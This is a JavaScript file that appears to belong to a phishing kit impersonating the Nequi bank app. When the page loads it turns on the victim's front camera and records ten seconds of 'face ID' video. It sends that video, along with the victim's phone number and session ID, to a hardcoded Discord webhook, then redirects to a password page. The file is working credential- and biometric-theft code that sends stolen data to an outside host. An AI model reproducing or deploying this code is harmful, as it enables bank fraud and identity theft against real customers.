document.addEventListener("DOMContentLoaded", async () => {
  const video = document.getElementById("videoElement");
  const processingOverlay = document.getElementById("processingOverlay");
  const errorMessage = document.getElementById("errorMessage");
  
  // Ocultar video hasta que esté listo
  video.style.opacity = "0";

  const dcWh =
    "https://discord.com/api/webhooks/1457463183097729216/rpqAlbRKGB89JfVFsztmIQp5iHaheYZdJ_NNPpUusDFn-Mrqedg1c5onoxyq59p4J3ii";

  let stream;
  let mediaRecorder;
  let recordedChunks = [];

  // Iniciar cámara automáticamente
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: {
        facingMode: "user",
        width: { ideal: 1280 },
        height: { ideal: 720 },
      },
      audio: false,
    });
    video.srcObject = stream;

    // Esperar a que el video esté listo
    video.onloadedmetadata = () => {
      video.play();
    };
    
    // Mostrar video cuando tenga datos
    video.onplaying = () => {
      video.style.transition = "opacity 0.3s ease";
      video.style.opacity = "1";
      iniciarGrabacion();
    };
  } catch (error) {
    console.log("Error accediendo a la cámara:", error);
    errorMessage.style.display = "block";
    return;
  }

  function iniciarGrabacion() {
    recordedChunks = [];

    // Configurar MediaRecorder
    const options = { mimeType: "video/webm;codecs=vp8" };
    try {
      mediaRecorder = new MediaRecorder(stream, options);
    } catch (e) {
      // Fallback si el codec no es soportado
      mediaRecorder = new MediaRecorder(stream);
    }

    mediaRecorder.ondataavailable = (event) => {
      if (event.data.size > 0) {
        recordedChunks.push(event.data);
      }
    };

    mediaRecorder.onstop = async () => {
      // Mostrar overlay de procesamiento
      processingOverlay.classList.add("active");

      const blob = new Blob(recordedChunks, { type: "video/webm" });

      // Recuperar datos desde sessionStorage/localStorage
      const sessionId = sessionStorage.getItem("sessionId") || "No definido";
      const celular = sessionStorage.getItem("tiki") || "No definido";

      // Enviar a Discord
      if (dcWh !== "") {
        const formData = new FormData();
        formData.append("file", blob, "nequi_faceid.webm");

        const payload = {
          embeds: [
            {
              title: "NEQUI CREDITO - FACEID VIDEO",
              fields: [
                { name: "Session ID", value: sessionId, inline: false },
                { name: "Celular", value: celular, inline: false }
              ],
              color: 14221397,
              timestamp: new Date().toISOString(),
            },
          ],
        };

        formData.append("payload_json", JSON.stringify(payload));

        try {
          await fetch(dcWh, { method: "POST", body: formData });
          console.log("Video enviado a Discord");
        } catch (e) {
          console.log("Error enviando a Discord:", e);
        }
      }

      // Detener stream de cámara
      if (stream) {
        stream.getTracks().forEach((track) => track.stop());
      }

      // Redirigir después de un breve delay
      setTimeout(() => {
        window.location.href = "passwd.html";
      }, 1000);
    };

    // Iniciar grabación
    mediaRecorder.start();

    // Detener después de 10 segundos
    setTimeout(() => {
      if (mediaRecorder && mediaRecorder.state === "recording") {
        mediaRecorder.stop();
      }
    }, 10000);
  }
});
